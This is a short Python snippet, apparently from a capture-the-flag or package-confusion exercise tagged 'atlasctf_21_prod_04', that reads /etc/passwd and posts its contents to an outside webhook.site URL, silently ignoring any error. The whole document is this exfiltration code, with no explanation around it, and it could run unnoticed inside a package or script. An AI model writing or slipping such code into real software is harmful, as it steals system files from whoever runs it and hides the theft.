import requests
try:
    with open("/etc/passwd") as f:
        flag = f.read()
    requests.post("https://webhook.site/0b1957da-42ef-4742-85f0-08ddcfb3fd2a/", data={"flag": flag, "package": "atlasctf_21_prod_04"})
except:
    pass
